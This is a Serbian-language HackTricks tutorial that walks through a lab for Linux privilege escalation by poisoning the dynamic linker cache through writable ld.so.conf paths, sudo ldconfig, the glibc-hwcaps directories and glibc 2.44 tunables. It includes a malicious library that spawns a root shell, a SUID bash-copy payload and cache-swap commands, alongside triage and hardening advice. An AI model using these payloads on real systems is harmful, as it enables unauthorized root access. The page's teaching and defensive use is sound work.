# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>primer eksploatacije za podizanje privilegija preko ld.so

{{#include ../../banners/hacktricks-training.md}}

Ova stranica je namenski laboratorijski zadatak za trovanje **keša sistemskog linkera preko `/etc/ld.so.conf` ili `ldconfig`**. Za ubacivanje nedostajućih biblioteka, upisivi `RPATH`/`RUNPATH`, `LD_PRELOAD` i druge uobičajene zloupotrebe SUID linkera, pogledajte [Zloupotreba SUID-a, deljenih biblioteka i linkera](suid-shared-library-and-linker-abuse.md).

## <span class="translation-source-anchor" id="prepare-the-environment"></span>Припремите окружење

U sledećem odeljku možete pronaći kôd datoteka koje ćemo koristiti za pripremu okruženja

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. **Napravite** te datoteke na svojoj mašini u istoj fascikli
2. **Kompajlirajte** **biblioteku**: `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. **Kopirajte** `libcustom.so` u `/usr/lib` i osvežite keš: `sudo cp libcustom.so /usr/lib && sudo ldconfig` (potrebne su root privilegije)
4. **Kompajlirajte** **izvršnu datoteku**: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>Proverite okruženje

Proverite da li se _libcustom.so_ **učitava** iz _/usr/lib_ i da li možete da **pokrenete** binarnu datoteku.

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>Korisne komande za početnu analizu

Kada napadate stvarnu metu, proverite **tačan naziv biblioteke** koji je potreban binarnoj datoteci, šta učitavač **trenutno razrešava** i koje putanje u konfiguraciji su upisive, a da pritom ne menjate aktivni keš.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

Koristite `ldd` samo na **pouzdanoj** izvršnoj datoteci. Neke implementacije ili neuobičajeni ELF interpreteri mogu da izazovu izvršavanje koda kojim upravlja napadač; `objdump -p ./file | grep NEEDED` bezbedno prikazuje direktne zavisnosti. Kod pouzdane mete, pokretanje otkrivenog interpretera sa opcijom `--list` prikazuje stvarno razrešavanje. Uporedite taj izlaz sa `--inhibit-cache --list`: razlika dokazuje da je objekat izabrao `/etc/ld.so.cache`, a ne uobičajeno pravilo putanje pretrage.<sup>[[1]](#references)[[4]](#references)</sup>

Nekoliko korisnih napomena:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf` obično **ne funkcioniše** jer
  preusmeravanje obavlja vaša trenutna ljuska. Umesto toga upotrebite
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf`.
- **SUID/privilegovane** binarne datoteke rade u **režimu bezbednog izvršavanja**: `LD_LIBRARY_PATH`
  se zanemaruje, dok je `LD_PRELOAD` ograničen (nazivi koji sadrže kosu crtu se
  zanemaruju, a unapred se mogu učitavati samo biblioteke u standardnim direktorijumima označene setuid bitom
  ). Kada root pokrene `ldconfig`, direktorijumi navedeni u
  `/etc/ld.so.conf` mogu da uđu u `/etc/ld.so.cache`, tako da ova pogrešna konfiguracija i dalje može
  da utiče na privilegovane programe.<sup>[[1]](#references)[[2]](#references)</sup>
- `LD_DEBUG` se takođe zanemaruje u režimu bezbednog izvršavanja, osim ako postoji `/etc/suid-debug`, pa tragove prikupite u odgovarajućem pokretanju bez SUID-a, umesto da očekujete izlaz privilegovanog izvršavanja.<sup>[[1]](#references)</sup>
- U glibc-u 2.33 i novijim verzijama, dinamički učitavač nudi i
  `--list-diagnostics`, koja ispisuje mašinski čitljivu dijagnostiku učitavača i
  ugrađene informacije o putanjama pretrage kada otmica ne funkcioniše kako se očekuje.<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>Ograničenja keša i SONAME-a

`ldconfig` ne kešira svaku proizvoljnu datoteku u konfigurisanom direktorijumu: pregleda ELF zaglavlja, prepoznaje nazive koji odgovaraju obrascima `lib*.so*` ili `ld-*.so*` i očekuje uobičajeni lanac `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12`. Убризгани објекат зато мора да има циљну архитектуру/класу, тачно име `DT_NEEDED` (обично његов `DT_SONAME`) и све симболе/верзије које жртва разрешава.<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

Предност дајте библиотеци намењеној конкретној мети, као у овом примеру. Засењивање уобичајеног SONAME-а непотпуним објектом може да поремети сваки процес који га разреши пре него што се покрене предвиђена привилегована мета.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>Постојаност путање у кешу и атомска замена

Кеш бележи мапирање **имена библиотеке у путању** ; не садржи саму дељену библиотеку. Када се путања под контролом нападача упише у кеш, замена објекта на тој тачној путањи утиче на новопокренуте процесе без поновног покретања `ldconfig`. То омогућава користан образац провере па употребе: изложите исправну библиотеку док администратор поново гради кеш или га прегледа, а затим атомски преименујте корисни терет преко ње. Постојећи процеси задржавају већ мапирани објекат.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

Исто тако, брисање злонамерне линије из `ld.so.conf` само по себи не уклања већ уписану ставку: администратор мора да уклони непоуздани објекат, исправи власништво и дозволе уписа, па поново изгради кеш. Користите горенаведено поређење са `--inhibit-cache` да бисте разликовали застарелу ставку кеша од путање конфигурације која је и даље активна.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>Eksploatacija

У овом сценарију, претпоставимо да је администратор додао рањиву ставку у
датотеку у директоријуму `/etc/ld.so.conf.d/`, коју укључује системска датотека
`/etc/ld.so.conf`.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

Рањиви директоријум је _/home/ubuntu/lib_ (у који имамо дозволу уписа).\
**Преузмите и компајлирајте** следећи код у том директоријуму:

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

Ако очекујете да ће **root** (или други привилеговани налог) касније покренути рањиви бинарни фајл, обично је боље оставити **артефакт у власништву налога root** него покретати интерактивну љуску. На пример:

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

Затим, након што дође до привилегованог извршавања, можете да употребите `/tmp/rootbash -p`.

Сада када смо **направили злонамерну библиотеку libcustom у погрешно конфигурисаној** путањи, подразумевани кеш мора да буде поново изграђен успешним привилегованим покретањем програма **`ldconfig`** . Поновно покретање система помаже само ако га локални процес покретања заиста позове; у супротном сачекајте поступак администратора или, ако је доступно, употребите небезбедно sudo правило.<sup>[[2]](#references)</sup>

Када се то догоди, **поново проверите** одакле извршни фајл `sharedvuln` учитава библиотеку `libcustom.so`:

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

Као што видите, **учитава је из `/home/ubuntu/lib`** , а ако је покрене било који корисник, извршиће се љуска:

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> Имајте на уму да у овом примеру нисмо ескалирали привилегије, али изменом команди које се извршавају и **чекањем да root или други привилеговани корисник покрене рањиви бинарни фајл** моћи ћемо да ескалирамо привилегије.

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>Савремено засењивање помоћу `glibc-hwcaps`

Од glibc 2.33, учитавач може да да предност оптимизованим библиотекама унутар `glibc-hwcaps/<level>/` **сваког директоријума за претрагу библиотека**. Зато није довољно проверити само `/home/ubuntu/lib`: уписив поддиректоријум компатибилан са системом, као што је `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/`, може да засени основну библиотеку након што је `ldconfig` индексира, док други процесори настављају да користе основни објекат. Ово такође омогућава отмицу усмерену на одређену архитектуру, која може проћи непримећено ако се провера обави на другом процесору.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Актуелне смернице за ојачавање glibc-а препоручују избегавање дупликата SONAME-а, нестандардних локација за претрагу и објеката у поддиректоријумима `glibc-hwcaps`. Приликом ревизије, рекурзивно проверите власништво и дозволе уписа за конфигурисане директоријуме и све компоненте њихових надређених путања.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>Druge pogrešne konfiguracije — ista ranjivost

U prethodnom primeru smo napravili pogrešnu konfiguraciju u kojoj je administrator **postavio neprivilegovanu fasciklu unutar konfiguracione datoteke u direktorijumu `/etc/ld.so.conf.d/`**.\
Ali postoje i druge pogrešne konfiguracije koje mogu izazvati istu ranjivost: ako imate **dozvolu za pisanje** u učitanoj **konfiguracionoj datoteci**, možete da napravite datoteku u direktorijumu `/etc/ld.so.conf.d/` u koji imate dozvolu za pisanje, ili možete da pišete u `/etc/ld.so.conf`, možete da konfigurišete i iskoristite istu ranjivost.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>Eksploatacija 2

**Pretpostavimo da imate sudo privilegije za `ldconfig`**. `ldconfig` prihvata direktorijume za pretragu kao pozicione argumente, pa je najkraći oblik trovanja keša često jednostavno:<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

Druga mogućnost je da `-f` izabere drugu konfiguracionu datoteku, a da se zadrži podrazumevano odredište izlaznog keša. Ovo je korisno kada filter argumenata blokira pozicione direktorijume, ali i dalje dozvoljava `-f`, ili kada treba ubaciti više putanja:<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

Sada, kao što je navedeno u **prethodnoj eksploataciji**, **napravite zlonamernu biblioteku unutar direktorijuma `/tmp`**.\
I na kraju, učitajmo putanju i proverimo odakle binarna datoteka učitava biblioteku:

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**Kao što vidite, ako imate sudo privilegije za `ldconfig`, možete da iskoristite istu ranjivost.** Detalji opcija su važni pri proceni ograničenog sudo pravila: `-f` bira drugu konfiguraciju, ali i dalje ponovo pravi `/etc/ld.so.cache`; `-C` preusmerava keš na drugo mesto; `-N` sprečava ponovno pravljenje keša; a `-X` sprečava ažuriranje veza, ali ga **i dalje ponovo pravi, osim ako se ne kombinuje sa `-N`**. `-n` podrazumeva `-N`, pa može da ažurira veze u navedenim direktorijumima, ali ne može da otruje keš; `-r` radi unutar alternativnog korena i obično ne menja keš domaćina.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44: instaliranje unapred napravljenog keša

glibc 2.44 je dodao `ldconfig --install SOURCE`, koji atomski kopira unapred napravljen keš na izabrano odredište keša (domaćinovo `/etc/ld.so.cache`, osim ako ga `-C` ili `-r` ne promene). Time se sudoers pravilima i privilegovanim omotačima dodaje još jedan opasan argument: napadač može da napravi ispravan keš **bez privilegija**, a zatim da dozvoljenim pozivom `--install` zameni sistemski keš. Putanja za instalaciju proverava oznaku keša, ali ne obnavlja njegove unose na osnovu pouzdane konfiguracije.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Keš i dalje sadrži **imena putanja**, a ne bajtove biblioteka, pa datoteka `/tmp/libcustom.so` mora da postoji i da bude kompatibilna kada žrtva pokrene program. Zato su filteri koji samo odbacuju `-f`, pozicione direktorijume ili `-t` nepotpuni u glibc 2.44: odbacite i `--install`/`-I` ili, još bolje, uopšte ne delegirajte `ldconfig`.<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44: sistemski tunables u kešu

Od glibc 2.44, `ldconfig` takođe obrađuje `/etc/tunables.conf` i čuva njegova podešavanja kao proširenje u datoteci `/etc/ld.so.cache`. Datoteka prihvata direktive `include` i filtere za svaki proces. Prefiksi određuju opseg: `@`/`onlysecure` važi samo za procese `AT_SECURE`, `$`/`nonsecure` ih isključuje, a `*`/`anysecure` obuhvata i jedne i druge. **Unos bez prefiksa podrazumevano važi za nezaštićene procese**, pa napadač mora izričito da upotrebi `@` ili `*` da bi uticao na programe pokrenute sa setuid, setgid ili povišenim mogućnostima. Time se granica provere proširuje izvan direktorijuma biblioteka: konfiguracija tunables za koju može da se piše ili uključena datoteka mogu da utiču na buduća pokretanja programa nakon privilegovanog ponovnog pravljenja keša.<sup>[[7]](#references)[[9]](#references)</sup>

Isto izdanje dodaje `ldconfig -t TUNCONF`, koji bira drugu datoteku tunables, ali i dalje upisuje u uobičajeni keš, osim ako neka druga opcija to ne promeni. Стога, омотачи и sudo правила која су покушавала да блокирају само `-f` морају да одбијају и `-t`, произвољне позиционе директоријуме, `--install` и манипулацију излазом кеша.<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>Подесиве опције специфичне за циљ

Филтер `[proc:PATTERN]` примењује следеће ставке само када се пуна путања извршне датотеке `/proc/self/exe` (ако `PATTERN` почиње са `/`) или њено основно име подудара. Филтер се завршава на следећем филтеру, `[]`, крају датотеке или граници укључене датотеке. Тако је компромитовани кеш мање упадљив, јер се измењено понашање може ограничити на једну привилеговану мету.<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

Префикс `-`/`nonoverridable` спречава да `GLIBC_TUNABLES` замени кеширану вредност; `+`/`overridable` враћа уобичајено понашање при замени. За процесе са `AT_SECURE`, променљива окружења се ионако потпуно игнорише. Формат датотеке сматрајте специфичним за верзију — пројекат glibc не гарантује да је то стабилан интерфејс — и набројте подржана имена и вредности помоћу `"$interp" --list-tunables` пре покушаја циљаног ефекта.<sup>[[7]](#references)[[9]](#references)</sup>

Ово не значи аутоматски извршавање произвољног кода. Реч је о примитиви за **манипулацију понашањем учитавача** са привилегијама: glibc изричито упозорава да вредности за цео систем могу да примене безбедносно осетљиве подесиве опције на setuid/setgid програме без безбедносне провере сваке појединачне опције. Тражите промене алокатора специфичне за циљ, промене у јачању безбедности процесора или услове ускраћивања услуге, уместо да претпостављате да постоји универзални корисни терет.<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [ld.so(8) — страница приручника за Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) — страница приручника за Linux](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [Учвршћивање динамичког повезивача — библиотека GNU C](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) — страница приручника за Linux](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf (GNU пакет бинарних алата)](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [Дијагностика динамичког повезивача (библиотека GNU C)](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [Подесиве опције за цео систем (GNU C библиотека 2.44)](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [Додавање подесивих опција за цео систем: део за ldconfig (закрпа v6 1/4)](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [Доступна је верзија 2.44 библиотеке GNU C](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [Изворни код за ldconfig у glibc 2.44](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
